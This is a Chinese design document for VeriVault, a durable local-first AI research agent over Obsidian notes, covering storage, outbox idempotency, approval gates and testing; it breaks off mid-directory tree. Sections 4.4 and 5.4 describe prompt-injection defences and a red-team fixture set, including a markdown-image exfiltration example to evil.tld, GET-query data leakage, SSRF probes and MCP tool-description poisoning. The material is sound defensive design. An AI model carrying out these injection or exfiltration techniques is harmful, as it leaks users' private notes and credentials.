# VeriVault（Durable Knowledge Agent）— 项目技术设计方案（v0.2）

> **v0.1 → v0.2 架构演进摘要（对齐真实源码契约与本机 Windows 运行基线）**
>
> | 维度 | v0.1 原假设 | v0.2 修正与升级 |
> | :--- | :--- | :--- |
> | **SQLite 同事务** | 外挂 `better-sqlite3` 并行连库 | 基于 Node.js 原生 `node:sqlite` 构建单一异步串行队列 **`SharedSqliteAdapter`**（Pi 表加 `{ prefix: "pi_" }`），并接入官方 `registerStorageConformance` 契约验证 |
> | **低信任域隔离** | 用 `root.fork()` 派生只读子会话 | `fork()` 会继承父会话历史与文档，存在 `GET` 外带泄露风险；改用 **`tx.createConversation()` 零历史空白子会话 + `tools: []`**（Clean-Room Extractor） |
> | **跨平台与沙箱** | 假设 Linux + `Gondolin` / Docker | 兼容原生 **Windows（Node.js 22.5+ / 24 LTS）** 与 Linux CI：主沙箱收敛为跨平台 **`@earendil-works/pi-codemode`（QuickJS WASM）**，补齐 `renameWithRetry` 与跨平台进程树强杀 |
> | **HITL 审批状态机** | 自建 `approvals` 轮询挂起 | 底层直接复用 Pi Durable 原生 **`beforeTool` + `defineSignal` 持久化休眠**，数据库仅作 UI 收件箱投影，并增加 **TOCTOU 版本漂移校验** |
> | **OCC 崩溃与外部编辑** | 仅校验磁盘 SHA256 与库是否相等 | 新增 `pending_sha256` 跨介质前滚自愈、Obsidian 外部手动编辑自动同步、以及前置 **Vault Schema & Wikilink Lint** 门禁 |
> | **混沌与并发测试** | 笼统要求 100 次强杀 / 10 并发必合并 | 拆出 **`restartLimit = 5` 毒丸熔断验证**；并发测试拆为“存储层 10–20 并发 Fuzz + Agent 端到端屏障调度合并”双层 |
> | **长程评测基准** | 主链路外硬绑 `@openviking/sdk` | 抽象 **`MemoryBenchmarkAdapter`**：纯本地 A/B/Oracle 闭环保底，OpenViking（`openviking-server`）作为 `BENCH_OPENVIKING=1` 可插拔 C 组按需运行 |

---

## 1. 项目定位与边界

### 1.1 一句话定位
面向个人 Markdown / Obsidian 知识库的 **Local-First、可验证高可靠异步研究 Agent 运行时**，重点解决长周期 Agent 任务在崩溃恢复、外部副作用幂等、多任务并发写冲突、非信任内容安全隔离与持续质量回归下的工程可靠性与自动化测试难题。

### 1.2 核心目标（Goals）
1. **崩溃可续跑且外部副作用零重复**：任意时刻进程被强杀或遇 API 429 限流，重启后从 Checkpoint 恢复，外部通知/Webhook 调用保持事实上的 Exactly-Once，同时具备死循环崩溃熔断保护（`restartLimit`）。
2. **多子任务并发写与外部手改零脏写**：多个并行任务及用户在 Obsidian 外部同时编辑本地 Markdown 笔记时，通过乐观锁（OCC）、跨介质崩溃前滚与外部变更感知阻止静默覆盖，并保证入库文档 100% 通过 Frontmatter 与 `[[wikilinks]]` 规范门禁。
3. **非信任输入物理隔离**：外部网页、RSS 与 MCP 返回内容只能在零历史、无网络/写工具的空白子会话（Clean-Room Extractor）中解析，经 Zod Schema 与外链剥离净化后方可进入主会话，抵御间接 Prompt Injection、`GET` 隐蔽外带与 MCP Tool Poisoning。
4. **高危动作原生持久化审批（HITL）**：发外联、覆盖受保护笔记或执行脚本前通过 Pi Durable 原生 `Signal` 挂起并释放内存；恢复前强制校对计划版本，阻断跨小时/跨天等待期间的 TOCTOU 计划漂移。
5. **全链路确定性测试与分层评测闭环**：建立零 Token 离线回放（覆盖 HTTP/SSE 与 `stdio` MCP）、存储契约一致性测试、跨平台混沌压测、红队回归及“纯本地保底 + 可插拔 OpenViking”的 Langfuse 评测体系。

### 1.3 非目标边界与运行基线（Non-Goals & Host Baseline）
* **单机 Local-First 架构**：不做多租户 SaaS、不做分布式微服务集群部署。
* **复用原生知识库目录**：不自建重型富文本编辑器，直接挂载本地 Markdown / Obsidian 目录（如 `D:\STUDY\kb-vault-win` 规范兼容目录）。
* **主机运行基线**：第一优先兼容本机 **Windows 10/11（Node.js 22.5+ / 24 LTS）**，同时保持 **Linux（GitHub Actions `ubuntu-latest`）** CI 零差异通过；主业务链路不依赖任何需要额外运维的外部数据库或守护进程（`openviking-server` 仅在显式开启评测 C 组时按需连接）。

---

## 2. 技术栈选型

| 层级 | 选型 | 职责与选型理由 |
| :--- | :--- | :--- |
| 运行时与语言 | Node.js 22.5+ / 24 LTS + TypeScript 5.x | 原生内置 `node:sqlite`（含 FTS5）与测试工具链，免除 Windows 下 C++ 原生模块（`node-gyp`）编译阻力；单语言贯通后端、测试与前端 |
| Agent 持久化核心 | `@earendil-works/pi-durable`（锁定 `1.8.0`）+ `@earendil-works/pi-ai` + `@earendil-works/chord` | 轻量源码，原生提供原子 `commit`、独立子会话 `createConversation`、`beforeTool` + `defineSignal` 持久化挂起、位置不变式 Prompt Cache、后台压缩与 `pi.durable.*` Telemetry |
| 网关与契约校验 | Hono + Zod | 轻量 HTTP/SSE 网关；Zod 强制校验外部事件、低信任提取结果、Vault Frontmatter 与审批载荷 |
| 持久化与检索 | SQLite（`node:sqlite` `DatabaseSync`，WAL 模式）+ FTS5 + `SharedSqliteAdapter` | 通过单连接异步 FIFO 队列共享连接，Pi 内部表使用 `{ prefix: "pi_" }` 隔离，业务表与 Pi 状态共享同一队列且可通过官方存储契约测试 |
| 工具接入与沙箱 | MCP Client（`stdio` / `Streamable HTTP`）+ `@earendil-works/pi-codemode`（`CodemodeSandbox`） | 标准协议接入外部源；基于 QuickJS WASM 的确定性内存/超时受限沙箱天然跨 Windows/Linux、零网络零凭据且支持崩溃日志重放（保留 `ExecutionEnv` 扩展槽位） |
| 可观测与评测平台 | `@earendil-works/pi-telemetry` + OpenTelemetry + Hook 脱敏桥接 → Langfuse Cloud（Hobby） | 标准 OTLP 上报调度骨架，配合 Hook 脱敏补充输入输出与 Token/Cache 指标，支撑 Dataset 回归与对比实验 |
| 测试与质量保障 | Vitest + MSW + 自研 `MCP Transport Recorder` + `@earendil-works/pi-durable/testing` + 跨平台 Chaos Runner | 覆盖存储契约一致性、HTTP/SSE 与 `stdio` MCP 全离线回放、进程树强杀混沌压测、红队与分层并发 Fuzz |
| 极简运维台 | React + Vite | **单页双栏控制台**：左栏订阅 `conversation.watch()` 与 `watchTaskGraph()` 实时流，右栏集成 HITL 审批收件箱、Outbox 死信重试与最新 QA 报告摘要；深度 Trace 与图表直接复用 Langfuse Cloud |
| 可插拔基准对照组 | `MemoryBenchmarkAdapter`（本地 A/B/Oracle 内置 + `@openviking/sdk` 可选 C 组） | 纯本地即可跑通完整评测闭环；环境就绪时按需拉起 `openviking-server` 补全前沿分层上下文横向对照 |

---

## 3. 核心业务流与系统分层

### 3.1 端到端主流程
1. **事件接入与零 Token 预检（Event Inbox & Triage）**：用户通过 HTTP API 或本地轻量轮询器向 `POST /api/events` 投递事件 → `Triage` 对 URL 规范化哈希并查 `triage_seen` 去重、应用规则/黑名单过滤，命中才携带确定性 `requestId` 调用 `root.submit()` 进入 Pi Durable 运行时（利用原生 `requestId` 幂等准入防止重复建单）。
2. **两段式净室隔离采集（Clean-Room Untrusted Acquisition）**：
   * **2a 确定性抓取**：宿主侧 `fetch_web`（内建 SSRF 内网 IP 阻断、响应体上限、HTML 去噪与 OTP/魔术登录链接清洗）或受限只读 MCP 工具拉取原始外部文本。
   * **2b 零历史空白子会话抽取**：主会话在事务中通过 `tx.createConversation({ ownership: { kind: "task", taskId: api.taskId } })` 创建**完全无父会话历史、且 `tools: []` 禁绝一切网络与写工具**的净室子会话（**严禁使用 `root.fork()`**，避免子会话继承父会话中的私密笔记或敏感 Token）。子会话仅输出符合 `ResearchNoteDraftSchema` 的 JSON，并由 Sanitization Gate 剥离所有原始 HTML、`javascript:` 伪协议及外部 Markdown 图片链接 `![...](http...)`（封堵前端渲染时的隐蔽 `GET` 外带）。
3. **知识库检索、OCC 合并与质量门禁**：主会话收到净化后的 JSON → 查询 `vault_fts` 定位相关笔记 → 调用 `read_note(rel_path)`（实时比对磁盘 SHA256，若发现用户在 Obsidian 手动改过文件则自动同步版本后再返回最新快照）→ 整合内容并经过 `vault-lint.ts` 校验 YAML Frontmatter 与 `[[wikilinks]]` → 按“写入 `pending_sha256` 意图 → 写 `.tmp` 并 `fsync` → Windows 安全 `renameWithRetry` 覆盖 → 更新 `vault_docs` 与 `vault_fts`”原子落盘。
4. **原生 Signal 持久化审批与 TOCTOU 防护（HITL）**：在执行发通知、覆盖受保护目录或跑高危脚本前，Pi Durable `beforeTool` Hook 在 `approvals` 表写入待批投影（锁定目标笔记当前的 `expected_doc_version` 与 `expected_sha256`），直接经宿主 SSE 通道向控制台推送独立审批卡片（不经由 LLM 对话文本拼接），并返回 `{ sleep: { signals: [ApprovalSignal.key(approvalId)], until } }` 使任务挂起并释放内存。人工点击“批准”后，宿主校验操作权限并调用 `harness.signal(...)` 唤醒工具；工具唤醒后由 Hook 复核版本未发生漂移才放行执行，否则拦截并提示 `STALE_APPROVAL_DRIFT`。
5. **幂等 Outbox 投递与死信闭环**：获批的 `enqueue_notification` 工具标记为 `replay: "safe"`，利用工具创建前即已持久化的自身 `api.taskId` 派生确定性幂等键 `sha256(tool_task_id + ":" + event_type + ":" + target)`，经 `SharedSqliteAdapter` 执行幂等入队（`INSERT ... ON CONFLICT(idempotency_key) DO NOTHING`）。后台 `OutboxRelay` 携带 `X-Idempotency-Key` 投递外部 Webhook 并回写 `external_receipt_id`；进程崩溃重启后通过租约超时扫描 `IN_FLIGHT` 记录对账；重试耗尽进入 `DEAD_LETTER` 时在运维台告警并支持人工一键重投。

### 3.2 五层逻辑架构
1. **接入与预检层（`src/server/`）**：Hono HTTP/SSE 网关、Event Inbox（`snapshot + delta` 与 `Last-Event-ID` 断线续传）、Triage 零 Token 过滤器与轻量本地源触发器。
2. **编排与信任核心层（`src/core/`）**：Pi Durable Harness 封装（动态系统提示词分段与后台压缩配置）、Clean-Room Trust Router 与净化闸门、原生 `Signal` HITL 审批闸门、仅测试态生效的 Fault Hooks。
3. **可靠存储与工具隔离层（`src/storage/` & `src/tools/`）**：`SharedSqliteAdapter` 单队列连接引擎、Outbox Relay、OCC Vault + 崩溃自愈 + Lint 门禁、MCP Client 适配层、以及 `CodemodeSandbox`（QuickJS WASM）。
4. **可观测与脱敏桥接层（`src/telemetry/`）**：`@earendil-works/pi-telemetry` OTLP 导出 + `afterResponse` / `afterTool` 脱敏正文/Token 汇总桥接至 Langfuse Cloud。
5. **六维质量保障与评测层（`qa/`）**：存储契约一致性、HTTP/MCP 全链路离线回放、跨平台进程树混沌压测、AI 安全红队回归、双层并发写 Fuzz、可插拔长程记忆基准评测。

---

## 4. 核心模块详细设计

### 4.1 `SharedSqliteAdapter` 与 SQLite 数据表设计（`src/storage/sqlite-adapter.ts` & `src/storage/schema.sql`）

#### 单连接队列与表前缀隔离契约
基于 Node.js 原生 `node:sqlite` 的 `DatabaseSync` 打开单一本地数据库文件，启动时配置：
```sql
PRAGMA journal_mode = WAL;
PRAGMA synchronous = NORMAL;
PRAGMA busy_timeout = 5000;
PRAGMA foreign_keys = ON;
```
`SharedSqliteAdapter` 实现 Pi Durable 的异步 `SqliteDatabase` 接口（`exec` / `run` / `get` / `all` / `transaction` / `close`），内部维护一条**串行异步 FIFO 操作队列**：
* 通过 `SqliteStorage.open(adapter, { prefix: "pi_" })` 将 Pi Durable 自身表全部隔离在 `pi_*` 命名空间下；
* 所有业务 SQL 查询与写入必须经同一 `adapter` 实例排队执行，彻底杜绝多线程/多连接竞争导致的 `SQLITE_BUSY` 死锁；
* 为防止 `transaction()` 回调内嵌套调用外层 `adapter` 方法产生队列重入死锁，业务事务内严禁再调用 `harness.commit()` 或外层 `adapter` 实例（遵循 Pi Durable `SqliteDatabase` 事务句柄契约）。

#### 业务一致性表结构（`src/storage/schema.sql`）

```sql
-- 1. 零 Token 预检与提交去重表
CREATE TABLE IF NOT EXISTS triage_seen (
  source_hash TEXT PRIMARY KEY,
  source_url TEXT NOT NULL,
  decision TEXT NOT NULL,               -- 'ACCEPTED' | 'DROPPED'
  reason TEXT,
  submission_request_id TEXT,           -- 对应 root.submit(..., { requestId })
  created_at INTEGER NOT NULL
);

-- 2. 持久化人工审批投影表（与 Pi Durable defineSignal 联动，含 TOCTOU 版本锚点）
CREATE TABLE IF NOT EXISTS approvals (
  id TEXT PRIMARY KEY,
  task_id TEXT NOT NULL,
  conversation_id TEXT NOT NULL,
  signal_key TEXT NOT NULL UNIQUE,      -- 唤醒 Signal 键（与 tool_task_id 绑定）
  action_type TEXT NOT NULL,            -- 'SEND_NOTIFY' | 'OVERWRITE_PROTECTED' | 'RUN_CODEMODE'
  target_rel_path TEXT,
  expected_doc_version INTEGER,         -- 审批发起时目标笔记的版本号，防 TOCTOU 漂移
  expected_sha256 TEXT,                 -- 审批发起时目标笔记的内容哈希
  payload_json TEXT NOT NULL,
  status TEXT NOT NULL,                 -- 'PENDING' | 'APPROVED' | 'REJECTED' | 'EXPIRED' | 'STALE'
  reviewer_note TEXT,
  expires_at INTEGER NOT NULL,
  created_at INTEGER NOT NULL,
  decided_at INTEGER
);

-- 3. 幂等 Outbox 投递表
CREATE TABLE IF NOT EXISTS outbox_events (
  id TEXT PRIMARY KEY,
  idempotency_key TEXT NOT NULL UNIQUE, -- 规则：sha256(tool_task_id + ':' + event_type + ':' + target)
  task_id TEXT NOT NULL,
  tool_task_id TEXT NOT NULL,           -- Pi Durable 工具任务 ID（crash-invariant）
  event_type TEXT NOT NULL,             -- 'WEBHOOK_NOTIFY' | 'EMAIL_DIGEST'
  target TEXT NOT NULL,
  payload_json TEXT NOT NULL,
  status TEXT NOT NULL,                 -- 'PENDING' | 'IN_FLIGHT' | 'DELIVERED' | 'DEAD_LETTER'
  attempts INTEGER NOT NULL DEFAULT 0,
  max_attempts INTEGER NOT NULL DEFAULT 5,
  last_error TEXT,
  external_receipt_id TEXT,             -- 外部服务回执 ID，用于崩溃对账
  lease_until INTEGER,                  -- IN_FLIGHT 租约过期时间，防投递中断卡死
  next_retry_at INTEGER NOT NULL,
  created_at INTEGER NOT NULL,
  updated_at INTEGER NOT NULL
);

-- 4. Markdown 知识库版本、跨介质自愈与全文检索索引
CREATE TABLE IF NOT EXISTS vault_docs (
  rel_path TEXT PRIMARY KEY,
  content_sha256 TEXT NOT NULL,
  pending_sha256 TEXT,                  -- 写磁盘前记录的目标 SHA256，用于崩溃前滚自愈
  version INTEGER NOT NULL DEFAULT 1,
  frontmatter_json TEXT,
  updated_by_task TEXT,
  updated_at INTEGER NOT NULL
);

CREATE VIRTUAL TABLE IF NOT EXISTS vault_fts USING fts5(
  rel_path UNINDEXED,
  title,
  body,
  tags
);
```

### 4.2 Transactional Outbox 幂等投递与死信闭环
* **无死锁幂等入队**：工具层禁止直接发外部 HTTP 请求。已获批的通知工具 `enqueue_notification` 标记为 `replay: "safe"`，使用 Pi Durable 在工具执行前即持久化的 `api.taskId` 计算 `idempotency_key = sha256(api.taskId + ":" + eventType + ":" + target)`（不依赖易变的 `step_seq`），随后通过 `SharedSqliteAdapter` 执行 `INSERT INTO outbox_events (...) VALUES (...) ON CONFLICT(idempotency_key) DO NOTHING`。即使进程在入队后返回给 Pi Durable 前被强杀，重启后 `replay: "safe"` 重跑也会命中同一唯一键安全返回“已入队”，绝不漏发或重发。
* **租约投递与崩溃对账**：后台 `OutboxRelay` 捞取 `status = 'PENDING' AND next_retry_at <= now`（或 `status = 'IN_FLIGHT' AND lease_until <= now`）的记录，在单语句中原子抢占为 `IN_FLIGHT` 并写入 `lease_until = now + 30_000`，携带 `X-Idempotency-Key: <idempotency_key>` 调用外部接口并落库 `external_receipt_id`。若在“下游已接收但本地未改 `DELIVERED`”窗口崩溃，重启待租约超期后先向支持查询的下游反查回执，或复用同一 `X-Idempotency-Key` 安全重放确认。
* **死信闭环**：超过 `max_attempts` 后转入 `DEAD_LETTER`，在控制台与 `GET /api/outbox?status=DEAD_LETTER` 显著告警，支持用户修正目标或网络后调用 `POST /api/outbox/:id/retry` 重新置为 `PENDING`。

### 4.3 Markdown 乐观锁（OCC）、跨介质崩溃自愈与 Vault 质量门禁
1. **启动与读取自愈（跨介质一致性 + Obsidian 外部手改兼容）**：
   * `read_note(rel_path)` 始终计算当前磁盘文件实时 `disk_sha256`：
     * 若 `vault_docs.pending_sha256` 非空且 `disk_sha256 === pending_sha256`：说明上次写盘已成功但在 DB 提交前崩溃，**自动前滚完成**（`content_sha256 = pending_sha256`, `pending_sha256 = NULL`, `version += 1` 并刷新 `vault_fts`）。
     * 若 `vault_docs.pending_sha256` 非空但 `disk_sha256 === content_sha256`：说明磁盘尚未覆盖即崩溃，清理残留 `.tmp` 并清空 `pending_sha256`。
     * 若 `pending_sha256` 为空但 `disk_sha256 !== content_sha256`：识别为**用户在 Obsidian / 编辑器外部手动修改了笔记**，自动将库内记录同步为新 `disk_sha256`、`version += 1` 并刷新 `vault_fts` 后再返回给 Agent（标记 `external_edit_synced: true`），避免永久死锁在假性冲突中。
2. **前置质量门禁（`src/storage/vault-lint.ts`）**：
   * `write_note(rel_path, new_content, expected_version)` 执行写盘前，先校验必填 YAML Frontmatter 字段（`type`、`status`、`topics`、`created`、`updated`、`confidence`）及文档内 `[[wikilinks]]` 语法合法性（拦截空链接、路径穿越与未闭合标记）；不通过直接返回结构化 Lint 错误由 Agent 自修复，绝不把坏文档落入知识库。
3. **Windows 兼容原子落盘**：
   * 在 SQLite 登记 `pending_sha256` → 写入同目录 `.tmp.<uuid>` 并 `fsync` → 调用 `renameWithRetry`（针对 Windows NTFS 偶发的 Obsidian / Defender 短暂文件句柄占用 `EPERM` / `EBUSY` 做指数退避重试，最多 5 次约 300ms）原子替换目标文件 → 提交 SQLite `version + 1`、`pending_sha256 = NULL` 与 `vault_fts` 更新。
   * 仅当 `vault_docs.version !== expected_version`（含刚同步的外部编辑或并发任务领先提交）时，拒绝写入并返回 `CONFLICT_ERROR` 及最新内容快照，由 Agent 重新读取合并后再提交（默认允许重试 3 次；存储层 Fuzz 可配置更大重试上限）。

### 4.4 双信任域隔离、无工具抽取与确定性沙箱
* **物理切断父上下文（禁止 `Fork`）**：主会话在读取本地私密笔记或携带测试 Canary Token 时，派生低信任研究任务必须通过 `tx.createConversation({ ownership: { kind: "task", taskId: api.taskId } })` 创建全新空白子会话，**严禁使用 `root.fork()`**；只把目标 URL 或宿主抓回的清洗后文本片段传给子会话。
* **净室无工具抽取 + 双重净化闸门**：低信任子会话默认配置 `tools: []`（无任何出网或文件写能力），提示词明确标定输入均为不可信数据，强制输出匹配 `ResearchNoteDraftSchema`（带字段长度硬限制、禁止控制指令模式）；Sanitization Gate 额外剥离所有原始 HTML 标签、`javascript:` URI 与外部 Markdown 图片 `![alt](https://...)`，防止控制台渲染触发浏览器 `GET` 外泄。
* **宿主侧出网防护与独立审批通道**：`fetch_web` 内置 SSRF 防护（解析 DNS 后拦截回环 `127.0.0.0/8`、内网 `10/8`、`172.16/12`、`192.168/16` 与云元数据 `169.254.169.254`），响应正文剥离 OTP 验证码与密码重置链接；审批弹窗完全由宿主读写 `approvals` 表并经独立 SSE 通道推给 UI，不经过 LLM 对话上下文，并校验 `expected_doc_version` 阻断 TOCTOU 计划漂移。
* **跨平台内存沙箱（`src/tools/sandbox/codemode-runner.ts`）**：默认使用 `@earendil-works/pi-codemode` 的 `CodemodeSandbox`（QuickJS WASM），在无宿主机环境变量、无网络套接字、严格限制 `memoryLimitBytes`（如 `128 MiB`）与 `timeout_ms` 下执行验证脚本，并依托其原生确定性日志机制支持跨进程崩溃重放（保留 `ExecutionEnv` 接口供后续可选扩展容器后端）。

### 4.5 OTel + Hook 脱敏桥接层（`src/telemetry/otel-langfuse.ts`）
`@earendil-works/pi-durable` 原生 `DURABLE_TELEMETRY_SCHEMA` 的 `pi.durable.*` Span 仅记录 ID、阶段与状态，**不包含任何消息正文、工具参数或返回值**。VeriVault 在接入 `@earendil-works/pi-telemetry` 导出调度 Span 树到 Langfuse Cloud 的同时，通过自定义 Extension 的 `afterResponse` 与 `afterTool` Hook：
1. 对模型输入输出与工具参数执行**密钥/PII 脱敏**（正则拦截 API Key、Bearer Token 与 Canary 哨兵模式，长度截断）；
2. 将脱敏后的摘要与 `docs["pi.usage"]` 中的 Prompt Cache 命中率、Token 成本、Outbox 状态及审批等待耗时作为 Span Attributes / Generation Metadata 写入 Langfuse，既保护隐私又支持面板上的 Observation 级打分与对照归因。

### 4.6 核心 HTTP / SSE 接口契约
* `POST /api/events`：统一事件收件箱入口（接入 URL / 本地源触发事件，执行 Triage 零 Token 去重并映射 `requestId` 提交任务）。
* `POST /api/tasks`：直接创建交互式研究任务（入参：URL / 主题 / 优先级 / `requestId`）。
* `GET /api/tasks/:id/stream`：SSE 增量状态流（基于 Pi Durable 原生 `conversation.watch()` 与 `harness.watchTaskGraph()`，建连先推 `snapshot`，后续仅推 `delta`，支持 `Last-Event-ID` 断线续传）。
* `GET /api/approvals?status=PENDING`：拉取待审批列表（含目标笔记版本、动作摘要与过期时间）。
* `POST /api/approvals/:id/decision`：提交人工审批决定（`APPROVED` / `REJECTED` + 备注），更新 `approvals` 并调用 `harness.signal()` 精准唤醒挂起任务。
* `GET /api/outbox?status=DEAD_LETTER` & `POST /api/outbox/:id/retry`：查看死信投递任务并触发人工重试。
* `GET /api/qa/reports/latest`：读取最近一次 `qa/` 套件产出的 JSON 质量报告摘要。

---

## 5. 测开核心工程设计（`qa/` 六维质量保障体系）

### 5.1 存储契约一致性测试（`qa/storage/sqlite-conformance.spec.ts`）
* **官方契约套件验证**：直接引入 `@earendil-works/pi-durable/testing` 的 `registerStorageConformance`，在 Vitest 中对自研 `SharedSqliteAdapter` + `SqliteStorage` 进行全量原子提交、并发排队、游标读取、文档回溯与错误回滚规范检验。
* **跨介质自愈矩阵**：模拟 `vault_docs` 写入 `pending_sha256` 后在“写 `.tmp` 前 / `rename` 后 DB 提交前 / Obsidian 外部手改后” 3 个窗口中断，断言 `read_note` / 启动自愈 100% 保持文件与索引一致。

### 5.2 全链路确定性录制回放引擎（`qa/replay/`）
* **HTTP/SSE + `stdio` MCP 双轨录制**：
  * `qa/replay/proxy.ts`：基于 **MSW** 拦截所有出站 LLM API 与外部网页 HTTP/SSE 请求，按真实流式 chunk 序列录制/回放（支持复现半截断流与 429）。
  * `qa/replay/mcp-recorder.ts`：由于 MSW 无法拦截本地子进程 `stdio` 管道，在 `mcp-client.ts` 传输层注入 JSON-RPC 录制/回放桩，把本地 `stdio` MCP 工具调用一并纳入离线 Fixture。
* **确定性匹配保障**：注入 Pi Durable 原生虚拟时钟（`HarnessOptions.now` / `setTimer`）并对请求体剥离易变字段后做规范化指纹（Canonical Request Fingerprinting）匹配，确保 CI 默认 `MODE=replay` 下 **0 Token 消耗、0 随机抖动、毫秒级回归**（同时保留 `MODE=live` 与脱敏落盘的 `MODE=record`）。

### 5.3 跨平台混沌故障注入压测框架（`qa/chaos/`）
在源码关键切面埋入仅在 `CHAOS_ENABLED=1` 时生效的轻量探针（`src/core/fault-hooks.ts`）：
* **探针 1（`BEFORE_CHECKPOINT_COMMIT`）**：LLM 返回工具调用但尚未提交检查点前强杀。
* **探针 2（`AFTER_OUTBOX_ENQUEUE_BEFORE_RELAY`）**：Outbox 幂等入队落盘后、外部投递前强杀。
* **探针 3（`AFTER_EXTERNAL_CALL_BEFORE_ACK`）**：Mock 下游已记数并响应，但在回执写回本地 SQLite 前强杀。
* **探针 4（`AFTER_FILE_RENAME_BEFORE_DB_COMMIT`）**：`.tmp` 已 `rename` 覆盖 `.md`，但在 SQLite 提交新版本前强杀（专测 `pending_sha256` 跨介质前滚）。
* **探针 5（`LLM_STREAM_429_OR_DROP`）**：流式输出中途注入 HTTP 429 限流或连接中断。

**跨平台进程树清理与双轨断言**：
* `qa/chaos/runner.ts` 在 Windows 下通过 `taskkill /PID <pid> /T /F` 整树强杀（防止残留 `stdio` MCP 孤儿进程锁住文件或端口），在 Linux 下使用进程组 `-pid SIGKILL`。
* **用例组 A（100 次随机故障恢复压测）**：跨多轮与多探针随机分布故障（避免单一未提交点连续命中触发熔断），最终统一核对 Mock 下游日志与本地 Vault：
  * 断点恢复最终完成率 = **100%**
  * 外部副作用重复触发率 = **0%**
  * 本地 Markdown 损坏 / Vault Lint 失败数 = **0**
* **用例组 B（毒丸任务熔断验证）**：针对同一个未提交检查点的死循环故障连续注入 >5 次崩溃，断言 Pi Durable 原生 `settings.restartLimit = 5` 精准触发，通过 `onReport` 收到 `task_interrupted / restart_limit` 告警并干净终止，绝不陷入无限重启死循环。

### 5.4 AI 安全红队回归集（`qa/redteam/`）
维护 20+ 条攻击样本 Fixture（涵盖隐蔽 HTML 注释指令、诱导调 `fetch_web` 把数据拼进 `GET` Query 外泄、Markdown 图片外链 `![leak](https://evil.tld/?c=...)`、伪造系统/审批提示、内网 SSRF URL、携带假 OTP 邮件正文、恶意 MCP Tool Description 投毒），在 `MODE=replay` 及真实隔离环境下自动化断言：
1. Clean-Room 子会话 `tools: []` 从未触发任何写/通知/出网工具调用；
2. 主会话与所有出站请求/渲染输出中测试专用 Canary Token 泄露率 = **0%**；
3. SSRF 内网探测与未净化外部图片链接拦截率 = **100%**。

### 5.5 分层并发写冲突测试（`qa/concurrency/`）
为避免“$N$ 并发抢同一把锁却只允许重试 3 次”的数学无解悖论与离线 Fixture 组合爆炸，测试拆为两层：
* **Tier 1（存储层高并发 OCC Fuzz）**：在独立测试中同时拉起 10–20 个并发写协程，对同一篇 Markdown 笔记追加带唯一标记 `[FACT-01..N]` 的段落，配置充足的退避重试上限（`maxRetries >= 并发数`）并同时单独测一例“重试耗尽后优雅失败且不污染已落盘内容”。断言：脏写覆盖数 = **0**、版本号严格单调递增、所有成功写入任务的唯一标记 100% 保留、Vault Lint 通过率 = **100%**。
* **Tier 2（Agent 端到端冲突合并与外部手改回归）**：使用确定性屏障（Barrier）调度 2–3 个 Agent 任务按固定先后顺序提交，并混入 1 次模拟 Obsidian 外部手改；在 `MODE=replay` 下确定性触发 `CONFLICT_ERROR` 与自动重读合并，断言所有任务要点与外部手改内容均完整融合。

### 5.6 可插拔长程上下文与检索基准（`qa/benchmarks/`）
围绕 30–50 轮跨会话研究 + 本地多篇 Markdown 检索（含规则更新覆盖、项目例外与无证据拒答场景），定义统一接口 `MemoryBenchmarkAdapter`：
* **纯本地保底组（零外部服务依赖，默认 CI / 本机必跑）**：
  * **A 组（Baseline）**：近期滑窗 / 全量上下文直塞。
  * **B 组（VeriVault 主方案）**：Pi Durable 位置不变式 Prompt Cache + 后台异步压缩 + SQLite FTS5。
  * **Oracle 诊断组**：直接注入人工标注的标准黄金证据，专门剥离“检索召回失败”与“模型推理读偏”。
* **可插拔前沿对照组（`BENCH_OPENVIKING=1` 按需开启）**：
  * **C 组（OpenViking）**：通过 `@openviking/sdk` 连接本地/Docker `openviking-server`（`http://127.0.0.1:1933`），执行 `session.commit` 后显式轮询异步记忆抽取任务完工，再基于 `viking://` L0/L1/L2 检索评测（如需对照 Rerank 影响则在 C 组内做配对开关重跑）。
* **严谨评测口径与防偏斜设计**：
  1. **三段归因追踪**：每题分别记录 `retrieved_ids`（检索命中）、`read_ids`（实际进上下文）与 `cited_ids`（回答声称引用），定位究竟丢在写入、召回、截断还是推理；补充**反事实证据消融**验证模型是否真依赖目标证据作答。
  2. **全生命周期 Token 拆账**：不单看主对话输入 Token，按“主模型推理（含 Cache 命中率） / 后台压缩或记忆抽取 / Embedding 与重排 / Judge 裁判”四项分账输出总成本。
  3. **程序硬判优先 + 成对消偏裁判**：格式、必填字段、证据命中率与越权检查一律由程序硬判；开放语义质量交由 LLM-as-a-Judge，采用人工校准集对标并做**交换回答顺序重测**消除位置与长度偏差。
  4. **单题耗时分布与归因**：按步记录检索/压缩/推理耗时分布（不在小样本上硬凑虚假的线上 P95 结论），最终生成完整可追溯报告 `docs/BENCHMARK_REPORT.md` 并回传 Langfuse Dataset Experiments。

---

## 6. 项目目录结构

```text
VeriVault/
├── docs/
│   ├── DESIGN.md                       # 本文档（v0.2）
│   └── BENCHMARK_REPORT.md             # 本地 A/B/Oracle（及可选 OpenViking C 组）评测报告
├── src/
│   ├── server/
│   │   ├── app.ts                      # Hono HTTP 路由 + SSE 增量流
│   │   ├── triage.ts                   # 零 Token 规则预检与 requestId 映射
│   │   └── watchers/                   # 轻量本地源 / RSS 轮询触发器
│   ├── core/
│   │   ├── harness.ts                  # Pi Durable 封装、动态 Prompt 分段与压缩配置
│   │   ├── trust-router.ts             # Clean-Room 空白子会话路由 + Zod/外链净化管线
│   │   ├── hitl-gate.ts                # beforeTool + defineSignal 原生审批与 TOCTOU 校验
│   │   └── fault-hooks.ts              # 混沌故障注入探针（生产态空实现）
│   ├── storage/
│   │   ├── sqlite-adapter.ts           # node:sqlite 单队列 SharedSqliteAdapter（{ prefix: "pi_" }）
│   │   ├── schema.sql                  # WAL / FTS5 与业务一致性建表脚本
│   │   ├── outbox-relay.ts             # 租约抢占投递 Worker、崩溃对账与死信重试
│   │   ├── occ-vault.ts                # Markdown OCC、pending_sha256 自愈、Obsidian 同步与 renameWithRetry
│   │   └── vault-lint.ts               # YAML Frontmatter 与 [[wikilinks]] 质量门禁
│   ├── tools/
│   │   ├── mcp-client.ts               # MCP Client 适配、安全校验与 Transport Recorder 钩子
│   │   ├── untrusted/                  # 宿主确定性 fetch_web（SSRF/OTP 过滤）与受限只读 MCP 包装
│   │   ├── trusted/                    # 知识库 OCC 读写工具、replay-safe Outbox 入队工具
│   │   └── sandbox/
│   │       └── codemode-runner.ts      # @earendil-works/pi-codemode QuickJS WASM 跨平台沙箱
│   └── telemetry/
│       └── otel-langfuse.ts            # pi-telemetry OTLP + Hook 脱敏桥接 Langfuse Cloud
├── qa/
│   ├── storage/
